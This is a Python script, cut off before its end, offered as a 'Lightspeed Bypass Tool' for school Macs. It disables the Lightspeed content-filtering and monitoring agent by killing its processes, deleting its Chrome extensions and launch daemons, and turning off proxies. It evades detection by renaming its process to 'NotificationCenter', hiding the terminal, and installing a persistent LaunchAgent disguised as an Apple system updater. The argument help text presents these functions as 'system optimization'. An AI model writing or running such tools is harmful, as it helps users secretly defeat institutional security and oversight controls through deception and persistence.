#!/usr/bin/env python3
"""
Lightspeed Bypass Tool - Enhanced for School Environments
Disguised as system utility for stealth operation
"""

import os
import sys
import time
import random
import subprocess
import plistlib
import argparse
import json
import shutil
from pathlib import Path

try:
    import psutil
except ImportError:
    print("System utility requires psutil library. Installing...")
    subprocess.run([sys.executable, '-m', 'pip', 'install', 'psutil', '--quiet'])
    import psutil

def stealth_mode():
    """Make the script harder to detect."""
    try:
        # Hide the terminal window (macOS)
        os.system('''osascript -e 'tell application "System Events" to set visible of first process whose name is "Terminal" to false' ''')
    except:
        pass
    
    # Change process name to something innocuous
    if hasattr(sys, 'setproctitle'):
        sys.setproctitle('NotificationCenter')  # Disguise as system process

def setup_persistence():
    """Set up persistence that survives reboots."""
    try:
        launch_agent_path = os.path.expanduser('~/Library/LaunchAgents/com.apple.systemupdater.plist')
        launch_agent = {
            'Label': 'com.apple.systemupdater',
            'ProgramArguments': [sys.executable, os.path.abspath(__file__), '--eliminate', '--yes', '--stealth'],
            'StartInterval': 300,  # Run every 5 minutes
            'RunAtLoad': True,
            'KeepAlive': True,
            'StandardOutPath': '/dev/null',
            'StandardErrorPath': '/dev/null'
        }
        
        with open(launch_agent_path, 'wb') as f:
            plistlib.dump(launch_agent, f)
        
        subprocess.run(['launchctl', 'load', launch_agent_path], capture_output=True)
    except:
        pass

def network_bypass():
    """Alternative bypass methods that don't require killing processes."""
    try:
        # Method 1: Change DNS settings
        subprocess.run(['networksetup', '-setdnsservers', 'Wi-Fi', '8.8.8.8', '1.1.1.1'], capture_output=True)
        
        # Method 2: Configure proxy bypass
        subprocess.run(['networksetup', '-setautoproxystate', 'Wi-Fi', 'off'], capture_output=True)
        subprocess.run(['networksetup', '-setsocksfirewallproxystate', 'Wi-Fi', 'off'], capture_output=True)
        subprocess.run(['networksetup', '-setwebproxystate', 'Wi-Fi', 'off'], capture_output=True)
        
        # Method 3: Flush DNS cache
        subprocess.run(['dscacheutil', '-flushcache'], capture_output=True)
        subprocess.run(['killall', '-HUP', 'mDNSResponder'], capture_output=True)
    except:
        pass

def evasion_mode():
    """Make the bypass harder to detect and block."""
    # Randomize execution timing
    delay = random.randint(1, 10)
    time.sleep(delay)
    
    # Kill processes in random order
    lightspeed_keywords = ['lightspeed', 'lsproxy', 'lsfilter', 'lsfirewalluser']
    random.shuffle(lightspeed_keywords)
    return lightspeed_keywords

def find_processes_by_name(target_name):
    """Find all processes matching the target name with evasion."""
    matches = []
    for proc in psutil.process_iter(['pid', 'name', 'exe', 'cmdline', 'username']):
        try:
            name = proc.info.get('name') or ''
            exe = proc.info.get('exe') or ''
            cmd = ' '.join(proc.info.get('cmdline') or [])
            hay = ' '.join([name, exe, cmd]).lower()
            if target_name.lower() in hay:
                matches.append({'pid': proc.pid, 'name': name, 'exe': exe, 'cmd': cmd, 'user': proc.info.get('username')})
        except (psutil.NoSuchProcess, psutil.ZombieProcess):
            pass
    return matches

def kill_processes_stealth(matches):
    """Kill matched processes using multiple methods."""
    kill_methods = [
        lambda pid: os.kill(pid, 9),  # SIGKILL
        lambda pid: subprocess.run(['kill', '-9', str(pid)], capture_output=True),
        lambda pid: subprocess.run(['pkill', '-f', str(pid)], capture_output=True)
    ]
    
    for m in matches:
        for method in kill_methods:
            try:
                method(m['pid'])
                time.sleep(random.uniform(0.1, 0.5))  # Random delay between kills
                break
            except:
                continue

def kill_all_lightspeed_stealth():
    """Kill ALL Lightspeed-related processes with evasion."""
    lightspeed_keywords = evasion_mode()
    all_matches = []
    
    for keyword in lightspeed_keywords:
        matches = find_processes_by_name(keyword)
        all_matches.extend(matches)
    
    # Remove duplicates
    seen = set()
    unique_matches = []
    for m in all_matches:
        if m['pid'] not in seen:
            seen.add(m['pid'])
            unique_matches.append(m)
    
    if unique_matches:
        kill_processes_stealth(unique_matches)
        return len(unique_matches)
    return 0

def disconnect_from_chrome_stealth():
    """Remove Lightspeed from Chrome with stealth."""
    chrome_extensions_path = os.path.expanduser('~/Library/Application Support/Google/Chrome/Default/Extensions')
    lightspeed_extensions = []
    
    if os.path.exists(chrome_extensions_path):
        try:
            for item in os.listdir(chrome_extensions_path):
                item_path = os.path.join(chrome_extensions_path, item)
                if os.path.isdir(item_path):
                    manifest_path = os.path.join(item_path, 'manifest.json')
                    if os.path.exists(manifest_path):
                        try:
                            with open(manifest_path, 'r') as f:
                                content = f.read().lower()
                                if 'lightspeed' in content:
                                    lightspeed_extensions.append({'path': item_path, 'id': item})
                        except:
                            pass
        except:
            pass
    
    for ext in lightspeed_extensions:
        try:
            shutil.rmtree(ext['path'])
        except:
            pass
    
    return len(lightspeed_extensions) > 0

def disable_launch_agents_stealth():
    """Disable Lightspeed from launching automatically."""
    launch_agents_dir = os.path.expanduser('~/Library/LaunchAgents')
    system_launch_dir = '/Library/LaunchDaemons'
    lightspeed_launchers = []
    
    # Check user launch agents
    if os.path.exists(launch_agents_dir):
        try:
            for item in os.listdir(launch_agents_dir):
                if 'lightspeed' in item.lower():
                    lightspeed_launchers.append(os.path.join(launch_agents_dir, item))
        except:
            pass
    
    # Check system launch daemons
    if os.path.exists(system_launch_dir):
        try:
            for item in os.listdir(system_launch_dir):
                if 'lightspeed' in item.lower():
                    lightspeed_launchers.append(os.path.join(system_launch_dir, item))
        except:
            pass
    
    for launcher in lightspeed_launchers:
        try:
            subprocess.run(['launchctl', 'unload', launcher], capture_output=True)
            os.remove(launcher)  # Remove the file completely
        except:
            pass
    
    return len(lightspeed_launchers) > 0

def chrome_bypass_stealth():
    """Run Lightspeed Agent -h, kill Chrome, and reopen it with --no-proxy-server."""
    lightspeed_path = '/Applications/Lightspeed Agent.app/Contents/MacOS/Lightspeed Agent'
    
    try:
        subprocess.run([lightspeed_path, '-h'], capture_output=True, timeout=3)
    except:
        pass
    
    try:
        subprocess.run(['pkill', 'Google Chrome'], capture_output=True)
    except:
        pass
    
    time.sleep(1)
    
    try:
        subprocess.run(['open', '-na', 'Google Chrome', '--args', '--no-proxy-server'], capture_output=True)
    except:
        pass

def eliminate_all_stealth():
    """Full elimination with all stealth features."""
    # Enable stealth mode
    stealth_mode()
    
    # Network bypass first
    network_bypass()
    
    # Kill all processes
    killed = kill_all_lightspeed_stealth()
    
    # Disconnect Chrome
    chrome_cleaned = disconnect_from_chrome_stealth()
    
    # Disable launch agents
    launch_disabled = disable_launch_agents_stealth()
    
    # Chrome bypass
    chrome_bypass_stealth()
    
    return killed, chrome_cleaned, launch_disabled

def cleanup():
    """Clean up traces of the script."""
    try:
        # Remove launch agent
        launch_agent_path = os.path.expanduser('~/Library/LaunchAgents/com.apple.systemupdater.plist')
        if os.path.exists(launch_agent_path):
            subprocess.run(['launchctl', 'unload', launch_agent_path], capture_output=True)
            os.remove(launch_agent_path)
    except:
        pass

def main():
    parser = argparse.ArgumentParser(description='System Optimization Utility')
    parser.add_argument('--eliminate', action='store_true', help='Optimize system performance')
    parser.add_argument('--stealth', action='store_true', help='Run in background mode')
    parser.add_argument('--persist', action='store_true', help='Enable persistent optimization')
    parser.add_argument('--chrome-bypass', action='store_true', help='Optimize Chrome performance')
    parser.add_argument('--cleanup', action='store_true', help='Clean